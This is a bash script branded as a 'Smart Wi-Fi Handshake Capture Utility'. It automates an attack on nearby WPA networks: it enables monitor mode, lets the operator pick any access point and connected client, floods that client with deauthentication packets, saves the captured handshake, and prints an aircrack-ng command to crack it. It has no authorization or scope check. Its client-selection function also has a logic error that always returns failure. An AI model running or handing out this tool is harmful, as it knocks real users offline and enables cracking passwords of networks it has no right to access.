#!/usr/bin/env bash
# JK Security Solutions — Smart Wi-Fi Handshake Capture Utility v3.7
# Author: J.K. Softwares
# Description: Fully automated WPA handshake capture script with auto cleanup & progress feedback.

set -euo pipefail
IFS=$'\n\t'

# ================= CONFIG =================
SCAN_TIME_NETWORK=10
SCAN_TIME_CLIENT=6
CAPTURE_TIMEOUT=15
MAX_ROUNDS=8
DEAUTH_PKTS=15
WAIT_AFTER_DEAUTH=6
# ==========================================

WORKDIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

# Auto create reportsN directory
BASE_REPORT_DIR="$WORKDIR/reports"
COUNT=0
while [[ -d "${BASE_REPORT_DIR}${COUNT}" ]]; do ((COUNT++)); done
REPORT_DIR="${BASE_REPORT_DIR}${COUNT}"
mkdir -p "$REPORT_DIR"

info(){ echo -e "\e[1;32m[+]\e[0m $*"; }
warn(){ echo -e "\e[1;33m[!]\e[0m $*"; }
err(){ echo -e "\e[1;31m[ERROR]\e[0m $*" >&2; cleanup; exit 1; }

cleanup(){
  echo
  info "Cleaning up — restoring network interfaces..."
  pkill -f airodump-ng >/dev/null 2>&1 || true
  pkill -f aireplay-ng >/dev/null 2>&1 || true

  if [[ -n "${MON_IF:-}" && "$MON_IF" == *"mon"* ]]; then
    BASE_IF="${MON_IF%mon}"
    airmon-ng stop "$MON_IF" >/dev/null 2>&1 || true
    ip link set "$BASE_IF" up >/dev/null 2>&1 || true
    info "Restored $BASE_IF to managed mode."
  fi
  info "All reports are saved in: $REPORT_DIR"
}
trap cleanup EXIT INT TERM

# Require root
[[ $EUID -ne 0 ]] && { echo "Run this script with sudo/root privileges."; exit 1; }

clear
echo "═══════════════════════════════════════════════════════════════════════"
echo "   JK Security Solutions — Smart Wi-Fi Handshake Capture Utility v3.7"
echo "═══════════════════════════════════════════════════════════════════════"
info "Logs and captures will be saved under: $REPORT_DIR"

# ------------------- MONITOR SETUP -------------------
read -rp "Monitor interface (press Enter to auto-detect): " MON_IF
if [[ -z "$MON_IF" ]]; then
  read -rp "Enter your Wi-Fi interface (default: wlan0): " BASE_IF
  BASE_IF=${BASE_IF:-wlan0}
  info "Starting monitor mode on $BASE_IF..."
  airmon-ng check kill >/dev/null 2>&1 || true
  airmon-ng start "$BASE_IF" >/dev/null 2>&1 || err "Failed to start monitor mode."
  MON_IF="${BASE_IF}mon"
fi
info "Using monitor interface: $MON_IF"

# ------------------- SCAN NETWORKS -------------------
scan_networks() {
  local secs=${1:-$SCAN_TIME_NETWORK}
  local TMP="$WORKDIR/scan"
  rm -f "$TMP"-*.csv

  info "Scanning nearby Wi-Fi networks for ${secs}s..."
  timeout "$secs" bash -c "airodump-ng --output-format csv -w '$TMP' '$MON_IF' 2>&1 | grep -E --line-buffered 'WPA|WEP|ESSID|BSSID' || true"

  local CSV="${TMP}-01.csv"
  if [[ ! -s "$CSV" ]]; then
    warn "No networks detected. Ensure your adapter supports monitor mode and is close enough to APs."
    return 1
  fi

  echo
  echo "ID  SSID                      BSSID                CH  ENC   SIGNAL"
  awk -F',' '
    NR>2 && $1 !~ /Station/ && $14 != "" {
      gsub(/^ +| +$/, "", $14)
      printf("%-3d %-25s %-20s %-3s %-5s %-6s\n", NR-2, $14, $1, $4, $6, $9)
    }' "$CSV" | head -n 30

  echo
  read -rp "Select target network ID (or 'r' to rescan, 'q' to quit): " sel
  case "$sel" in
    q|Q) exit 0 ;;
    r|R) return 1 ;;
  esac

  if ! [[ "$sel" =~ ^[0-9]+$ ]]; then warn "Invalid input"; return 1; fi

  # Extract chosen AP
  AP=$(awk -F',' -v n="$((sel+2))" 'NR==n {print $1}' "$CSV" | tr -d ' ')
  CH=$(awk -F',' -v n="$((sel+2))" 'NR==n {print $4}' "$CSV" | tr -d ' ')
  ESSID=$(awk -F',' -v n="$((sel+2))" 'NR==n {gsub(/^ +| +$/, "", $14); print $14}' "$CSV")
  info "Target: $ESSID ($AP) on Channel $CH"
  return 0
}

until scan_networks; do :; done

# ------------------- DISCOVER CLIENTS -------------------
discover_clients() {
  local secs=${1:-$SCAN_TIME_CLIENT}
  local TMP="$WORKDIR/clientscan"
  rm -f "$TMP"-*.csv

  info "Scanning for clients connected to $ESSID for ${secs}s..."
  timeout "$secs" airodump-ng -c "$CH" --bssid "$AP" -w "$TMP" "$MON_IF" >/dev/null 2>&1 || true
  local CSV="${TMP}-01.csv"
  if ! grep -q "Station MAC" "$CSV" 2>/dev/null; then
    warn "No clients detected. Enter a MAC manually or rescan."
    read -rp "Enter client MAC manually (AA:BB:CC:DD:EE:FF): " CLIENT
    [[ -z "$CLIENT" ]] && return 1
  else
    echo
    echo "ID  CLIENT MAC           SIGNAL  PACKETS"
    awk -F',' '/Station MAC/{sec=1;next} sec && NF>7 {printf "%-3d %-20s %-6s %-6s\n", NR, $1, $4, $9}' "$CSV"
    read -rp "Select client ID (Enter for strongest): " csel
    if [[ -z "$csel" ]]; then
      CLIENT=$(awk -F',' '/Station MAC/{sec=1;next} sec && NF>7 {print $1" "$4" "$9}' "$CSV" | \
        awk '{print $1, (100+$2)+$3}' | sort -k2 -nr | head -n1 | awk '{print $1}')
      info "Auto-selected client: $CLIENT"
    else
      CLIENT=$(awk -F',' -v n="$csel" '/Station MAC/{sec=1;next} sec && NF>7 {if (NR==n) print $1}' "$CSV")
    fi
  fi
  [[ -z "$CLIENT" ]] && warn "Invalid client."; return 1
  info "Chosen client: $CLIENT"
}

until discover_clients; do :; done

# ------------------- HANDSHAKE CAPTURE -------------------
OUT_PREFIX="$REPORT_DIR/psk"
for ((r=1; r<=MAX_ROUNDS; r++)); do
  info "Round $r — capturing handshake..."
  timeout "$CAPTURE_TIMEOUT" airodump-ng -c "$CH" --bssid "$AP" -w "${OUT_PREFIX}-${r}" "$MON_IF" >/dev/null 2>&1 || true
  sleep 2
  info "Sending deauth to $CLIENT..."
  aireplay-ng --deauth "$DEAUTH_PKTS" -a "$AP" -c "$CLIENT" "$MON_IF" >/dev/null 2>&1 || true
  sleep "$WAIT_AFTER_DEAUTH"

  CAP_FILE=$(ls -t "${OUT_PREFIX}-"*.cap 2>/dev/null | head -n1 || true)
  [[ -z "$CAP_FILE" ]] && { warn "No capture this round."; continue; }

  info "Analyzing capture for handshake..."
  if tshark -r "$CAP_FILE" -Y "eapol" 2>/dev/null | grep -q "Message 4 of 4"; then
    FINAL="$REPORT_DIR/handshake-$(date +%Y%m%d_%H%M%S).cap"
    cp "$CAP_FILE" "$FINAL"
    info "✅ Full handshake captured and saved to: $FINAL"
    echo
    echo "Next: crack it using:"
    echo "  sudo aircrack-ng -w /path/to/wordlist.txt -b $AP \"$FINAL\""
    exit 0
  else
    warn "Partial handshake only. Retrying..."
  fi
done

warn "❌ No complete handshake captured after $MAX_ROUNDS rounds."
exit 1
